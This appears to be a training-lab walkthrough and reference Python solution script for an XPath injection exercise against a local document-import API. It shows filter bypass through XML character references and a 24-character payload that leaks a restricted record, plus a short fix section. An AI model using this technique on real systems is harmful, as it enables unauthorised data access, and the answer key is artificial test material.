# REST-VH-03 · Records import preview: a vendor XML type past three filters

**Goal:** get the restricted document DOC-2026-0242 (Data room scan exceptions: Project Halcyon) into an import
preview response.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding.
**API:** `POST http://127.0.0.1:8780/api/v2/documents/import-preview`.
**Level rules:** layered defences (a pattern, a raw-text screen, a length limit, a department list) and an unusual
way in (a vendor media type found only in the OpenAPI request body).

## 1. Sign in to the API

   ```http
   POST /api/auth/token HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/xml

   <tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
   ```

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
   ```

   The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every request below sends `Authorization: Bearer $TOKEN`.

## 2. The documented request

`GET /api/v2/openapi.json` documents the preview: a JSON batch of records (`label`, `department`, at most 20), and for
each record the registry documents of that department whose title starts with the label.

```http
POST /api/v2/documents/import-preview HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{"records":[{"label":"Architecture Review Board","department":"OPS"},{"label":"Treasury forecast 2027","department":"FIN"}]}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"records":[{"label":"Architecture Review Board","department":"OPS"},{"label":"Treasury forecast 2027","department":"FIN"}]}' \
  http://127.0.0.1:8780/api/v2/documents/import-preview
```

```json
{"batch":{"records":2,"duplicates":1,"new":1},"records":[{"line":1,"label":"Architecture Review Board","department":"OPS","status":"duplicate","matches":[{"id":"DOC-2026-0189","title":"Architecture Review Board Minutes (2026) rev 143",…},…]},{"line":2,"label":"Treasury forecast 2027","department":"FIN","status":"new","matches":[]}]}
```

A quote in a JSON label is refused before anything else happens (layer 1, the label pattern):

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"records\":[{\"label\":\"x'\",\"department\":\"FIN\"}]}" http://127.0.0.1:8780/api/v2/documents/import-preview
# {"error":{"code":"invalid_label","message":"label: 1 to 30 letters, digits, spaces or . , : ( ) & / -"}}
```

## 3. The way in: a second media type

The operation's `requestBody.content` in the OpenAPI document has two entries: `application/json` and
`application/vnd.nexacorp.records+xml`, the scanning vendor's export, with an example:

```http
POST /api/v2/documents/import-preview HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/vnd.nexacorp.records+xml

<records><record><label>Reporting Toolkit Guide</label><department>FIN</department></record></records>
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/vnd.nexacorp.records+xml' \
  --data-binary '<records><record><label>Reporting Toolkit Guide</label><department>FIN</department></record></records>' \
  http://127.0.0.1:8780/api/v2/documents/import-preview
```

The same preview comes back (DOC-2026-0028). The parser is hardened: a `<!DOCTYPE` is refused, so this is not XXE.

## 4. Layer 2: the import screen

A vendor file with a quote, `&apos;`, `&quot;`, `<!`, `<?`, `|` or the words `or`, `and`, `not` anywhere in it is
refused as a whole:

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/vnd.nexacorp.records+xml' \
  --data-binary "<records><record><label>x'</label><department>FIN</department></record></records>" \
  http://127.0.0.1:8780/api/v2/documents/import-preview
# {"error":{"code":"rejected_content","message":"The batch contains characters or words that are not allowed in record labels."}}
```

The screen reads the raw text. XML has other ways to write a character: numeric character references, which the
parser decodes after the screen has looked. `&#39;` is a quote:

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/vnd.nexacorp.records+xml' \
  --data-binary '<records><record><label>x&#39;</label><department>FIN</department></record></records>' \
  http://127.0.0.1:8780/api/v2/documents/import-preview
# {"error":{"code":"invalid_record","message":"Record 1 could not be checked."}}
```

Not `invalid_label`: the decoded quote passed the vendor label check (which only measures the length) and broke
the query. A model of it: `/registry/document[@classification!='restricted' and department='FIN' and
starts-with(title,'{label}')]`. The word `or` is screened too, but `&#111;r` is not the word `or` in the raw text.

## 5. Layer 3: 30 characters after decoding

The classic payload is too long once decoded:

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/vnd.nexacorp.records+xml' \
  --data-binary '<records><record><label>x&#39;) &#111;r @id=&#39;DOC-2026-0242&#39; &#111;r starts-with(title,&#39;x</label><department>FIN</department></record></records>' \
  http://127.0.0.1:8780/api/v2/documents/import-preview
# {"error":{"code":"invalid_label","message":"label: 1 to 30 characters."}}
```

The query appends `')` after the label. Instead of re-opening `starts-with(`, open a parenthesis around the
literal and let the query close it: `x')or@id=('DOC-2026-0242` (24 characters, no spaces needed: `)` ends the
`starts-with` call and `or` is still read as the operator). `and` binds tighter than `or`, so the predicate becomes
`(… and starts-with(title,'x')) or @id=('DOC-2026-0242')`, true for the restricted document whatever its
classification or department.

```http
POST /api/v2/documents/import-preview HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/vnd.nexacorp.records+xml

<records><record><label>x&#39;)&#111;r@id=(&#39;DOC-2026-0242</label><department>FIN</department></record></records>
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/vnd.nexacorp.records+xml' \
  --data-binary '<records><record><label>x&#39;)&#111;r@id=(&#39;DOC-2026-0242</label><department>FIN</department></record></records>' \
  http://127.0.0.1:8780/api/v2/documents/import-preview
```

```json
{"batch":{"records":1,"duplicates":1,"new":0},"records":[{"line":1,"label":"x')or@id=('DOC-2026-0242","department":"FIN","status":"duplicate","matches":[{"id":"DOC-2026-0242","title":"Data room scan exceptions: Project Halcyon","type":"report","version":1,"owner":"Victoria Ashdown","department":"EXEC","updated":"2026-11-28","classification":"restricted"}]}]}
```

The restricted document is in the preview. The lab is solved.

## 6. The fix

The patched build applies the label pattern to every format after parsing (the same `invalid_label` for
`x&#39;`), puts the values into the expression only as `DOMXPath::quote()` literals, and removes restricted and
above-clearance documents in code as well.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""REST-VH-03 reference solution: records import preview, a vendor XML type past three filters.

1. Sign in to the Workplace API (POST /api/auth/token) as jordan.reyes.
2. Read /api/v2/openapi.json: the import preview also takes the scanning vendor's XML media type.
3. Map the layers: JSON labels follow a strict pattern; a vendor file is screened for quotes, &apos;/&quot;,
   markup declarations and the words or/and/not; labels are limited to 30 characters.
4. Write the quote and the "o" of "or" as XML character references (&#39; &#111;): the screen reads the raw
   text, the parser decodes them, and the parsed label is concatenated into the query.
5. Close starts-with() and add "or @id=(" ... so the trailing "')" the query appends closes a parenthesis:
   x')or@id=('DOC-2026-0242 (24 characters) lists the restricted document.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request

LAB = "REST-VH-03"
USERNAME = "jordan.reyes"
TARGET = "DOC-2026-0242"
PREVIEW = "/documents/import-preview"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None

    def call(self, method, path, body=None, content_type=None):
        headers = {"Accept": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def json(self, method, path, body=None, content_type=None):
        status, text = self.call(method, path, body, content_type)
        try:
            return status, json.loads(text)
        except ValueError:
            return status, {}


def error_code(payload):
    return (payload.get("error") or {}).get("code") if isinstance(payload, dict) else None


def vendor_file(label, department):
    return f"<records><record><label>{label}</label><department>{department}</department></record></records>"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)

    api = Client(args.url)
    status, text = api.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{args.password}</password>"
                            "</tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"sign-in failed (HTTP {status})")
    api.token = token.group(1)
    log(f"signed in as {USERNAME}")

    # Way in: the OpenAPI entry lists a second media type for the request body.
    status, spec = api.json("GET", "/api/v2/openapi.json")
    content = (((spec.get("paths") or {}).get(PREVIEW) or {}).get("post") or {}).get("requestBody", {}).get("content", {})
    vendor = next((t for t in content if t != "application/json" and t.endswith("+xml")), None)
    if not vendor:
        finish(False, reason="the import preview has no XML media type in the OpenAPI document")
    log(f"import preview accepts {sorted(content)}; using {vendor}")
    status, listing = api.json("GET", "/api/v2/departments")
    codes = [d.get("code") for d in listing.get("departments") or [] if d.get("code")]
    department = "FIN" if "FIN" in codes else (codes[0] if codes else "FIN")
    endpoint = "/api/v2" + PREVIEW

    # Baseline: a normal vendor file works.
    status, reply = api.json("POST", endpoint, vendor_file("Reporting Toolkit Guide", department), vendor)
    log(f"baseline vendor file: HTTP {status}, batch {reply.get('batch')}")
    if status != 200:
        finish(False, reason=f"the vendor format is not accepted (HTTP {status} {error_code(reply)})")

    # Layer 1: JSON labels follow the pattern.  Layer 2: the raw vendor file is screened.
    status, reply = api.json("POST", endpoint, json.dumps({"records": [{"label": "x'", "department": department}]}),
                             "application/json")
    log(f"JSON label with a quote: HTTP {status} {error_code(reply)}")
    status, reply = api.json("POST", endpoint, vendor_file("x'", department), vendor)
    log(f"vendor label with a raw quote: HTTP {status} {error_code(reply)}")
    status, reply = api.json("POST", endpoint, vendor_file("x or y", department), vendor)
    log(f"vendor label with the word or: HTTP {status} {error_code(reply)}")

    # Quirk: character references are decoded after the screen. Does a decoded quote reach the query?
    status, reply = api.json("POST", endpoint, vendor_file("x&#39;", department), vendor)
    log(f"vendor label x&#39; (decodes to x'): HTTP {status} {error_code(reply)}")
    if error_code(reply) != "invalid_record":
        finish(False, reason=f"a decoded quote does not reach the query (HTTP {status} {error_code(reply)})")

    # Layer 3: 30 characters per decoded label. The query appends "')", so open a parenthesis for it.
    label = f"x&#39;)&#111;r@id=(&#39;{TARGET}"
    decoded = label.replace("&#39;", "'").replace("&#111;", "o")
    log(f"payload label {label!r} decodes to {decoded!r} ({len(decoded)} characters)")
    status, reply = api.json("POST", endpoint, vendor_file(label, department), vendor)
    matches = [m for r in reply.get("records") or [] for m in r.get("matches") or []]
    found = next((m for m in matches if m.get("id") == TARGET), None)
    if status != 200 or not found:
        finish(False, reason=f"the restricted record was not listed (HTTP {status} {error_code(reply)})")
    log(f"listed {found.get('id')}: {found.get('title')} ({found.get('classification')})")
    finish(True, document=found.get("id"), title=found.get("title"), classification=found.get("classification"),
           media_type=vendor, label=decoded)


if __name__ == "__main__":
    main()
```
